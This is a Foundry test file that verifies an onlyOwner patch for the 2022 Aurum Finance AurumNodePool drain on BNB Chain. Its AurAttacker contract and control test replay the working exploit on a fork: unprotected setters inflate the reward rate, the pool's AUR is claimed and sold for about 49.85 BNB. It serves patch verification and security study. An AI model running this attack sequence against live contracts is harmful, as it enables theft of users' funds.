// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Aurum Finance (AUR) AurumNodePool drain (BSC, Nov 2022).
//
// The fix (patch/fix.diff): `changeNodePrice()` and `changeRewardPerNode()` get the
// contract's existing `onlyOwner` modifier, like its other setters. The patched runtime in
// patch/runtime/<address>.hex is patch/src/AurumNodePool.sol compiled with the on-chain
// settings (solc 0.8.13, optimizer 200 runs) by crypto-training's
// scripts/build-poc-patch.mjs: the same code the EVM Playground runs in "Patched" mode,
// etched over AurumNodePool at the PoC's fork block.
//
// Run: _shared/run_poc.sh 2022-11-AUR_exp -vv

interface IAurumNodePoolPatchTest {
    struct NodeEntity {
        uint256 nodeId;
        uint256 creationTime;
        uint256 lastClaimTime;
    }

    function createNode(uint256 count) external;
    function changeNodePrice(uint256 newNodePrice) external;
    function changeRewardPerNode(uint256 _rewardPerDay) external;
    function claimNodeReward(uint256 _creationTime) external;
    function getNodes(address account) external view returns (NodeEntity[] memory nodes);
    function nodePrice() external view returns (uint256);
    function rewardPerDay() external view returns (uint256);
    function owner() external view returns (address);
}

interface IERC20PatchTest {
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
}

interface IRouterPatchTest {
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IAurumNodePoolPatchTest constant POOL = IAurumNodePoolPatchTest(0x70678291bDDfd95498d1214BE368e19e882f7614);
IERC20PatchTest constant AUR = IERC20PatchTest(0x73A1163EA930A0a67dFEFB9C3713Ef0923755B78);
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
IRouterPatchTest constant ROUTER = IRouterPatchTest(0x10ED43C718714eb63d5aA57B78B54704E256024E);

/// The attack from test/AUR_exp.sol (testExploit), split into its steps so the patched
/// test can expect the revert on each unprotected setter call.
contract AurAttacker {
    function buyAur() external payable {
        AUR.approve(address(POOL), type(uint256).max);
        AUR.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = WBNB;
        path[1] = address(AUR);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: msg.value}(
            0, path, address(this), block.timestamp + 60
        );
    }

    function setNodePrice(uint256 price) external {
        POOL.changeNodePrice(price);
    }

    function createNode() external returns (uint256 creationTime) {
        POOL.createNode(1);
        IAurumNodePoolPatchTest.NodeEntity[] memory nodes = POOL.getNodes(address(this));
        creationTime = nodes[0].creationTime;
    }

    function setReward(uint256 rewardPerDay) external {
        POOL.changeRewardPerNode(rewardPerDay);
    }

    function claim(uint256 creationTime) external {
        POOL.claimNodeReward(creationTime);
    }

    function sellAll() external {
        address[] memory path = new address[](2);
        path[0] = address(AUR);
        path[1] = WBNB;
        ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(
            AUR.balanceOf(address(this)), 0, path, address(this), block.timestamp + 60
        );
    }

    receive() external payable {}
}

contract AURPatchTest is Test {
    uint256 constant SEED = 0.01 ether;
    uint256 constant ATTACK_NODE_PRICE = 1_000_000_000_000_000_000_000; // 1,000 AUR
    uint256 constant ATTACK_REWARD_PER_DAY = 434_159_898_144_856_792_986_061_626_032;
    string constant PATCHED_RUNTIME = "patch/runtime/0x70678291bddfd95498d1214be368e19e882f7614.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_282_134); // same fork as test/AUR_exp.sol
        vm.label(address(POOL), "AurumNodePool");
        vm.label(address(AUR), "AUR");
        vm.label(WBNB, "WBNB");
        vm.label(address(ROUTER), "PancakeRouter");
    }

    function _applyPatch() internal {
        vm.etch(address(POOL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (AurAttacker attacker) {
        attacker = new AurAttacker();
        vm.deal(address(this), SEED);
        attacker.buyAur{value: SEED}();
    }

    /// The same +111 s the PoC moves the clock between createNode and the claim.
    function _advance() internal {
        vm.roll(23_282_171);
        vm.warp(1_669_141_486);
    }

    // -------------------------------------------------------------------------------------
    // Control: on the original contract anyone sets rewardPerDay and drains the pool's AUR.
    function test_vulnerable_rewardSetterDrainsPool() public {
        uint256 poolBefore = AUR.balanceOf(address(POOL));
        AurAttacker attacker = _newAttacker();
        attacker.setNodePrice(ATTACK_NODE_PRICE);
        uint256 creationTime = attacker.createNode();
        _advance();
        attacker.setReward(ATTACK_REWARD_PER_DAY);
        attacker.claim(creationTime);
        attacker.sellAll();

        emit log_named_decimal_uint("vulnerable: pool AUR before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool AUR after", AUR.balanceOf(address(POOL)), 18);
        emit log_named_decimal_uint("vulnerable: attacker BNB after (seed 0.01)", address(attacker).balance, 18);
        assertEq(POOL.rewardPerDay(), ATTACK_REWARD_PER_DAY, "anyone rewrote rewardPerDay");
        assertGt(address(attacker).balance, 49 ether, "the attacker cashes out ~49.85 BNB");
        assertLt(AUR.balanceOf(address(POOL)), poolBefore / 1000, "the pool's AUR is gone");
    }

    // -------------------------------------------------------------------------------------
    // Patched: both setter calls revert, the attacker's node only earns the real rate.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        assertEq(keccak256(address(POOL).code), keccak256(vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)))));
        uint256 rewardBefore = POOL.rewardPerDay();
        uint256 priceBefore = POOL.nodePrice();
        uint256 poolBefore = AUR.balanceOf(address(POOL));

        AurAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        attacker.setNodePrice(ATTACK_NODE_PRICE);
        assertEq(POOL.nodePrice(), priceBefore, "nodePrice unchanged");

        // The node price at the fork block already is 1,000 AUR, so the attacker can still
        // buy a node honestly, exactly as in the PoC.
        uint256 creationTime = attacker.createNode();
        _advance();

        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        attacker.setReward(ATTACK_REWARD_PER_DAY);
        assertEq(POOL.rewardPerDay(), rewardBefore, "rewardPerDay unchanged");

        uint256 poolBeforeClaim = AUR.balanceOf(address(POOL));
        attacker.claim(creationTime); // the claim pays the real rate for 111 s
        uint256 honestReward = rewardBefore * 111 / 86400;
        assertEq(poolBeforeClaim - AUR.balanceOf(address(POOL)), honestReward, "claim pays only the real rate");
        attacker.sellAll();

        emit log_named_decimal_uint("patched: rewardPerDay (AUR/day)", POOL.rewardPerDay(), 18);
        emit log_named_decimal_uint("patched: claim paid (AUR)", honestReward, 18);
        emit log_named_decimal_uint("patched: pool AUR before", poolBefore, 18);
        emit log_named_decimal_uint("patched: pool AUR after", AUR.balanceOf(address(POOL)), 18);
        emit log_named_decimal_uint("patched: attacker BNB after (seed 0.01)", address(attacker).balance, 18);
        assertGe(AUR.balanceOf(address(POOL)), poolBefore, "the pool keeps its AUR (node fee in > reward out)");
        assertLt(address(attacker).balance, SEED, "the attacker ends with less BNB than it spent");
    }

    /// The owner can still tune both parameters, and a node holder earns the configured rate.
    function test_patched_ownerSetsRewardAndHolderClaims() public {
        _applyPatch();
        // The fork state does not carry the pool's owner slot (slot 0, Ownable._owner);
        // give the pool a known owner for this test.
        address owner = makeAddr("aurumOwner");
        vm.store(address(POOL), bytes32(uint256(0)), bytes32(uint256(uint160(owner))));
        assertEq(POOL.owner(), owner);

        vm.startPrank(owner);
        POOL.changeNodePrice(500 ether);
        POOL.changeRewardPerNode(86_400 ether); // 1 AUR per second
        vm.stopPrank();
        assertEq(POOL.nodePrice(), 500 ether, "owner changed the node price");
        assertEq(POOL.rewardPerDay(), 86_400 ether, "owner changed the reward rate");

        AurAttacker holder = _newAttacker(); // an honest buyer: AUR from the pair, one node
        uint256 creationTime = holder.createNode();
        vm.warp(block.timestamp + 100);
        uint256 aurBefore = AUR.balanceOf(address(holder));
        holder.claim(creationTime);
        uint256 got = AUR.balanceOf(address(holder)) - aurBefore;
        emit log_named_decimal_uint("patched: holder claim after 100 s at 1 AUR/s", got, 18);
        assertEq(got, 100 ether, "100 s at 1 AUR/s");
    }
}
